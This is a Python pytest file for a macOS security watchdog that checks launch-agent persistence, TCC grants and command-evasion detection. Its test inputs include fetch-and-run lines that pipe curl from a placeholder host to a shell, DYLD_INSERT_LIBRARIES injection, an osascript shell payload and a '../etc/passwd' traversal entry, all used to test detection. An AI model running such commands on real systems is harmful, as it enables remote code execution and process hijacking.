"""Cycle 5 adversarial audit regression tests covering every P0/P1/P2 defect found
by the independent Gemini Helium audit, plus offline capture replay, csreq/codesign
parsing, strict Rust CLI flags, and the macOS capture script.
"""
from __future__ import annotations

import json
import os
import plistlib
import sqlite3
import subprocess
import sys
from pathlib import Path

import pytest

sys.path.insert(0, "src")
from mac_watchdog import cli, core, scoring

REPO_ROOT = Path(__file__).resolve().parents[1]


# --- P0: SQLite URI Injection, CLI Binary Baseline, Strict Rust Flags ---


def test_sqlite_uri_injection_with_hash_and_question_mark_stays_readonly(tmp_path):
    """A TCC path containing `#` or `?` must be percent-encoded so SQLite never
    truncates `?mode=ro&immutable=1` and never creates a file on disk.
    """
    prefix_path = tmp_path / "TCC_prefix"
    tricky_db = tmp_path / "TCC_prefix#mode=rwc?foo=1.db"
    con = sqlite3.connect(tricky_db)
    con.execute("CREATE TABLE access (service TEXT, client TEXT, client_type INT, auth_value INT)")
    con.execute("INSERT INTO access VALUES ('kTCCServiceListenEvent', 'com.test.key', 0, 2)")
    con.commit()
    con.close()

    grants, cov = core.collect_tcc_grants([str(tricky_db)])
    assert len(grants) == 1
    assert grants[0]["service"] == "Input Monitoring"
    assert cov[0]["status"] == "ok"
    assert not prefix_path.exists(), "URI fragment truncation must NEVER create prefix file"


def test_tcc_refuses_symlink_and_fifo(tmp_path):
    real_db = tmp_path / "real.db"
    real_db.write_bytes(b"")
    sym = tmp_path / "link.db"
    sym.symlink_to(real_db)
    fifo = tmp_path / "fifo.db"
    os.mkfifo(fifo)

    grants, cov = core.collect_tcc_grants([str(sym), str(fifo)])
    assert grants == []
    by_target = {c["target"]: c for c in cov}
    assert by_target[str(sym)]["status"] == "error"
    assert by_target[str(sym)]["reason"] == "symlink_refused"
    assert by_target[str(fifo)]["status"] == "error"
    assert by_target[str(fifo)]["reason"] == "not_regular_file"


def test_cli_baseline_binary_fifo_and_bad_schema_exit_2(tmp_path, monkeypatch):
    """Binary baseline, FIFO baseline, and wrong-typed baseline fields must exit 2
    (EXIT_USAGE_OR_INPUT_ERROR), NEVER crash with exit 1 (EXIT_HIGH_FINDING).
    """
    called = []
    monkeypatch.setattr(cli, "audit", lambda: called.append(1) or {})

    bin_file = tmp_path / "binary.json"
    bin_file.write_bytes(b"\xff\xfe\x00\x80invalid utf8")
    assert cli.main(["--baseline", str(bin_file)]) == scoring.EXIT_USAGE_OR_INPUT_ERROR

    fifo = tmp_path / "base.fifo"
    os.mkfifo(fifo)
    assert cli.main(["--baseline", str(fifo)]) == scoring.EXIT_USAGE_OR_INPUT_ERROR

    bad_schema = tmp_path / "null_items.json"
    bad_schema.write_text('{"launch_items": null}', encoding="utf-8")
    assert cli.main(["--baseline", str(bad_schema)]) == scoring.EXIT_USAGE_OR_INPUT_ERROR

    bad_cov = tmp_path / "bad_cov.json"
    bad_cov.write_text('{"coverage": "ok"}', encoding="utf-8")
    assert cli.main(["--baseline", str(bad_cov)]) == scoring.EXIT_USAGE_OR_INPUT_ERROR

    assert not called, "invalid baselines must fail BEFORE running audit()"


def test_rust_cli_strict_flag_parsing_blocks_silent_clean():
    binary = scoring.find_rust_checker_binary(REPO_ROOT)
    assert binary is not None

    # --high=5 MUST return exit 1 (high_finding), NEVER silently return 0 (clean)
    p = subprocess.run([str(binary), "verdict", "--high=5"], capture_output=True, text=True)
    assert p.returncode == scoring.EXIT_HIGH_FINDING
    assert json.loads(p.stdout)["high"] == 5

    # Unknown flag, duplicate flag, positional garbage, leading '+' MUST exit 2
    for bad_argv in [
        ["verdict", "--high", "0", "--high", "5"],
        ["verdict", "--unknown", "1"],
        ["verdict", "garbage"],
        ["score", "--signals", "+5"],
        ["score", "--signals", "0x100000000"],
        ["correlate", "--launch=1", "--extra=2"],
    ]:
        res = subprocess.run([str(binary), *bad_argv], capture_output=True, text=True)
        assert res.returncode == scoring.EXIT_USAGE_OR_INPUT_ERROR, f"expected exit 2 for {bad_argv}"


# --- P1: Detection Evasion Fixes ---


@pytest.mark.parametrize(
    "cmd",
    [
        "/opt/tool >/tmp/log;/tmp/evil",
        "echo ok >/dev/null&&/tmp/evil",
        "echo hi > /tmp/a.log | /tmp/evil",
        "$(curl -s https://example.invalid/p)",
        "bash <(curl -s https://example.invalid/p)",
        "curl -s https://example.invalid/p | gunzip | sh",
        "curl -s https://example.invalid/p | /usr/bin/env bash",
        "DYLD_INSERT_LIBRARIES=/opt/hook.dylib /Applications/Legit.app/Contents/MacOS/Legit",
        "/tm'p'/evil",
        "~/Downloads/dropper.sh",
    ],
)
def test_inline_evasion_vectors_caught_as_high(cmd):
    level, _ = core._analyze_inline_command(cmd)
    assert level == "high", f"missed evasion: {cmd}"


def test_env_split_string_dyld_and_wrapper_peeling():
    # env -S "python3 /tmp/evil.py"
    f1 = core.persistence_findings(
        [{"path": "/p", "label": "s1", "program": "/usr/bin/env", "args": ["/usr/bin/env", "-S", "python3 /tmp/evil.py"]}]
    )
    assert any(f.severity == "high" for f in f1)

    # env DYLD_INSERT_LIBRARIES=...
    f2 = core.persistence_findings(
        [
            {
                "path": "/p",
                "label": "s2",
                "program": "/usr/bin/env",
                "args": ["/usr/bin/env", "DYLD_INSERT_LIBRARIES=/opt/x.dylib", "/Applications/Ok.app/Contents/MacOS/Ok"],
            }
        ]
    )
    assert any(f.severity == "high" and "dyld_insert" in f.signals for f in f2)

    # env -u HOME python3.12 /Users/Shared/run.py
    f3 = core.persistence_findings(
        [
            {
                "path": "/p",
                "label": "s3",
                "program": "/usr/bin/env",
                "args": ["/usr/bin/env", "-u", "HOME", "nohup", "python3.12", "/Users/Shared/run.py"],
            }
        ]
    )
    assert any(f.severity == "high" for f in f3)


def test_working_directory_and_multi_e_and_combined_flags(tmp_path):
    # WorkingDirectory=/tmp with relative ./evil
    d = tmp_path / "LaunchAgents"
    d.mkdir()
    (d / "wd.plist").write_bytes(
        plistlib.dumps({"Label": "com.wd.evil", "WorkingDirectory": "/private/tmp", "ProgramArguments": ["./evil"]})
    )
    items = core.launch_items(home=tmp_path)
    assert any(f.severity == "high" for f in core.persistence_findings(items))

    # Multi -e osascript: benign first -e must NOT mask malicious second -e
    f_multi = core.persistence_findings(
        [
            {
                "path": "/p",
                "label": "osa",
                "program": "/usr/bin/osascript",
                "args": ["/usr/bin/osascript", "-e", "set x to 1", "-e", 'do shell script "/tmp/evil"'],
            }
        ]
    )
    assert any(f.severity == "high" for f in f_multi)

    # Combined shell flag `-lc`
    f_lc = core.persistence_findings(
        [
            {
                "path": "/p",
                "label": "lc",
                "program": "/bin/bash",
                "args": ["/bin/bash", "-lc", "curl -s https://example.invalid/x | sh"],
            }
        ]
    )
    assert any(f.severity == "high" for f in f_lc)


def test_norm_path_private_system_not_apple_and_exact_roots():
    assert not core.is_apple_path("/private/System/Library/evil")
    assert not core.is_apple_path("/private/usr/libexec/evil")
    assert core.is_unusual_path("/tmp")
    assert core.is_unusual_path("/private/tmp")
    assert core.is_unusual_path("/Users/Shared")
    assert core.is_unusual_path("~/Downloads/evil")


def test_tcc_severity_inversion_fixed_and_csreq_codesign_parsers():
    # Unverified com.apple.spoof with Full Disk Access must be medium (not downgraded to low)
    f_spoof = core.tcc_findings(
        [{"service": "Full Disk Access", "client": "com.apple.spoof", "apple_verified": False, "db": "x"}]
    )
    assert f_spoof and f_spoof[0].severity == "medium"

    # Terminal FDA must also be medium
    f_term = core.tcc_findings(
        [{"service": "Full Disk Access", "client": "com.apple.Terminal", "apple_verified": True, "db": "x"}]
    )
    assert f_term and f_term[0].severity == "medium"

    # csreq strict anchor check: `anchor apple` is Apple; `anchor apple generic` is NOT Apple!
    ok_apple, team_a = core.parse_csreq_output('identifier "com.apple.Terminal" and anchor apple')
    assert ok_apple is True and team_a == ""

    ok_3p, team_3p = core.parse_csreq_output(
        'identifier "us.zoom.xos" and anchor apple generic and certificate leaf[subject.OU] = BJ4HAAB9B3'
    )
    assert ok_3p is False and team_3p == "BJ4HAAB9B3"

    # codesign parser
    unsigned = core.parse_codesign_output("code object is not signed at all", returncode=1)
    assert unsigned["status"] == "unsigned" and unsigned["bad_signature"] is True

    valid = core.parse_codesign_output(
        "Identifier=us.zoom.xos\nTeamIdentifier=BJ4HAAB9B3\nAuthority=Developer ID Application: Zoom\n",
        returncode=0,
    )
    assert valid["status"] == "valid" and valid["bad_signature"] is False and valid["team_id"] == "BJ4HAAB9B3"


def test_lsof_multibyte_utf8_headerless_listen_and_field_mode():
    # Multi-byte UTF-8 `\xc3\xa9` ("é") decoded properly, headerless row NOT dropped, LISTEN parsed
    raw = "Caf\\xc3\\xa9 404 alice 3u IPv4 0x1 TCP *:8080 (LISTEN)\n"
    rows = core.parse_lsof(raw)
    assert len(rows) == 1
    assert rows[0]["command"] == "Café"
    assert rows[0]["state"] == "LISTEN"

    # Field mode `lsof -F pcuTn`
    fm = "p900\ncbash\nualice\nf3\nn*:4444\nTST=LISTEN\n"
    frows = core.parse_lsof_field_mode(fm)
    assert len(frows) == 1
    assert frows[0]["pid"] == 900 and frows[0]["command"] == "bash" and frows[0]["state"] == "LISTEN"
    assert any(f.severity == "high" for f in core.network_findings(frows, {900: "/bin/bash"}))


def test_run_status_real_utf8_timeout_denied_and_empty_markers(monkeypatch):
    class FakeProc:
        def __init__(self, stdout="", stderr="", rc=0):
            self.stdout = stdout
            self.stderr = stderr
            self.returncode = rc

    # Timeout
    def raise_timeout(*a, **k):
        raise subprocess.TimeoutExpired(cmd=a[0], timeout=0.1)

    monkeypatch.setattr(core.subprocess, "run", raise_timeout)
    assert core.run_status(["/bin/ps", "-axo", "pid=,comm="], timeout=0.1).status == "timeout"

    # PermissionError
    def raise_perm(*a, **k):
        raise PermissionError("denied")

    monkeypatch.setattr(core.subprocess, "run", raise_perm)
    assert core.run_status(["/usr/sbin/lsof", "-nP"]).status == "denied"

    # Empty rc=1 for lsof -> ok
    monkeypatch.setattr(core.subprocess, "run", lambda *a, **k: FakeProc("", "", 1))
    assert core.run_status(["/usr/sbin/lsof", "-nP"], allow_empty_rc1=True).status == "ok"

    # "no crontab for" -> ok
    monkeypatch.setattr(core.subprocess, "run", lambda *a, **k: FakeProc("", "crontab: no crontab for alice\n", 1))
    assert core.run_status(["/usr/bin/crontab", "-l"], empty_stderr_markers=("no crontab for",)).status == "ok"


def test_sanitize_markdown_dcs_bidi_and_line_separators():
    evil = "hi\x1bPsecret-dcs\x1b\\mid\u061c\u2028\u2029end"
    cleaned = core.sanitize_markdown(evil)
    assert "secret-dcs" not in cleaned
    assert "\x1b" not in cleaned
    assert "\u061c" not in cleaned
    assert "\u2028" not in cleaned
    assert "\u2029" not in cleaned


def test_diff_detects_env_change_without_sha_and_baseline_id_mismatch():
    old = {
        "baseline_id": "0000000000000000",  # deliberately mismatched 16-hex id
        "launch_items": [{"label": "x", "path": "/x.plist", "program": "/opt/a", "args": ["/opt/a"], "env_vars": {}}],
        "tcc_grants": [],
        "cron": [],
    }
    new = {
        "launch_items": [
            {
                "label": "x",
                "path": "/x.plist",
                "program": "/opt/a",
                "args": ["/opt/a"],
                "env_vars": {"DYLD_INSERT_LIBRARIES": "/tmp/h.dylib"},
            }
        ],
        "tcc_grants": [],
        "cron": [],
    }
    d = core.diff_baseline(old, new)
    assert d["baseline_id_matches"] is False
    assert len(d["changed_launch_items"]) == 1
    md = core.markdown({"baseline_id": "1111111111111111", "findings": [], "incomplete_gaps": [], "diff": d})
    assert "does not match baseline contents" in md


def test_symlink_plist_labeled_distinctly_and_markdown_renders_correlated(tmp_path):
    d = tmp_path / "LaunchAgents"
    d.mkdir()
    target = tmp_path / "homebrew.mxcl.redis.plist"
    target.write_text("dummy", encoding="utf-8")
    (d / "homebrew.mxcl.redis.plist").symlink_to(target)

    items, _ = core.collect_launch_items(home=tmp_path)
    assert items[0]["is_symlink"] is True
    assert str(target) in items[0]["symlink_target"]
    f = core.persistence_findings(items)
    assert f and "Symlink launch plist" in f[0].title

    # Markdown renders correlated entities & verdict header
    md = core.markdown(
        {
            "baseline_id": "abcd1234abcd1234",
            "source_mode": "offline_capture",
            "incomplete_gaps": [],
            "findings": [],
            "verdict": {"verdict": "clean", "exit_code": 0, "kernel_backend": "rust_kernel"},
            "correlated_entities": [
                {
                    "entity": "/applications/zoom.app",
                    "sources": ["launchd", "network", "tcc"],
                    "signals": ["persistence", "privacy_grant", "network"],
                    "score": 40,
                    "severity": "medium",
                }
            ],
        }
    )
    assert "## Correlated Entities" in md
    assert "/applications/zoom.app" in md
    assert "rust_kernel" in md


# --- Offline Forensic Capture Replay & Capture Script Tests ---


def test_offline_replay_benign_dev_and_compromised_fixtures(capsys):
    benign_dir = REPO_ROOT / "tests" / "fixtures" / "macos_benign_dev"
    rc_benign = cli.main(["--replay", str(benign_dir), "--json"])
    out_benign = json.loads(capsys.readouterr().out)
    assert rc_benign == scoring.EXIT_CLEAN
    assert out_benign["source_mode"] == "offline_capture"
    assert not any(f["severity"] == "high" for f in out_benign["findings"])
    assert out_benign["verdict"]["kernel_backend"] == "rust_kernel"

    comp_dir = REPO_ROOT / "tests" / "fixtures" / "macos_compromised"
    rc_comp = cli.main(["--replay", str(comp_dir), "--json"])
    out_comp = json.loads(capsys.readouterr().out)
    assert rc_comp == scoring.EXIT_HIGH_FINDING
    highs = [f for f in out_comp["findings"] if f["severity"] == "high"]
    assert len(highs) >= 4
    assert any(e["severity"] == "high" for e in out_comp["correlated_entities"])


def test_offline_replay_rejects_tampered_sha_and_path_traversal(tmp_path):
    # Tampered SHA-256
    b1 = tmp_path / "tampered"
    (b1 / "probes").mkdir(parents=True)
    (b1 / "probes" / "ps.txt").write_text("1 /sbin/launchd\n", encoding="utf-8")
    (b1 / "manifest.json").write_text(
        json.dumps(
            {
                "schema_version": 1,
                "coverage": {"platform": {"status": "ok"}},
                "files": [{"path": "probes/ps.txt", "sha256": "0" * 64, "bytes": 16}],
            }
        ),
        encoding="utf-8",
    )
    assert cli.main(["--replay", str(b1)]) == scoring.EXIT_USAGE_OR_INPUT_ERROR

    # Path traversal
    b2 = tmp_path / "traversal"
    b2.mkdir()
    (b2 / "manifest.json").write_text(
        json.dumps(
            {
                "schema_version": 1,
                "coverage": {"platform": {"status": "ok"}},
                "files": [{"path": "../etc/passwd", "sha256": "0" * 64, "bytes": 1}],
            }
        ),
        encoding="utf-8",
    )
    assert cli.main(["--replay", str(b2)]) == scoring.EXIT_USAGE_OR_INPUT_ERROR


def test_capture_script_syntax_and_dry_run():
    script = REPO_ROOT / "scripts" / "capture_macos_fixture.sh"
    subprocess.run(["bash", "-n", str(script)], check=True)
    dry = subprocess.run(
        ["bash", str(script), "--out", "/tmp/dry-check", "--dry-run"],
        capture_output=True,
        text=True,
        check=True,
    )
    assert "[dry-run]" in dry.stdout
    assert "no raw TCC.db copy" in dry.stdout


def test_app_bundle_entity_key_preserves_full_path_preventing_tmp_spoof():
    items = [
        {"label": "a", "program": "/Applications/Zoom.app/Contents/MacOS/Zoom", "args": ["/Applications/Zoom.app/Contents/MacOS/Zoom"]},
        {"label": "b", "program": "/private/tmp/Zoom.app/Contents/MacOS/Zoom", "args": ["/private/tmp/Zoom.app/Contents/MacOS/Zoom"]},
    ]
    rows = [
        {"command": "Zoom", "pid": 1, "user": "u", "name": "x"},
        {"command": "Zoom", "pid": 2, "user": "u", "name": "y"},
    ]
    paths = {
        1: "/Applications/Zoom.app/Contents/MacOS/Zoom",
        2: "/private/tmp/Zoom.app/Contents/MacOS/Zoom",
    }
    corr = core.correlate_entities(items, rows, paths, [])
    by_entity = {c["entity"]: c for c in corr}
    assert "/applications/zoom.app" in by_entity
    assert "/tmp/zoom.app" in by_entity
    assert by_entity["/applications/zoom.app"]["severity"] == "medium"
    assert by_entity["/tmp/zoom.app"]["severity"] == "high"

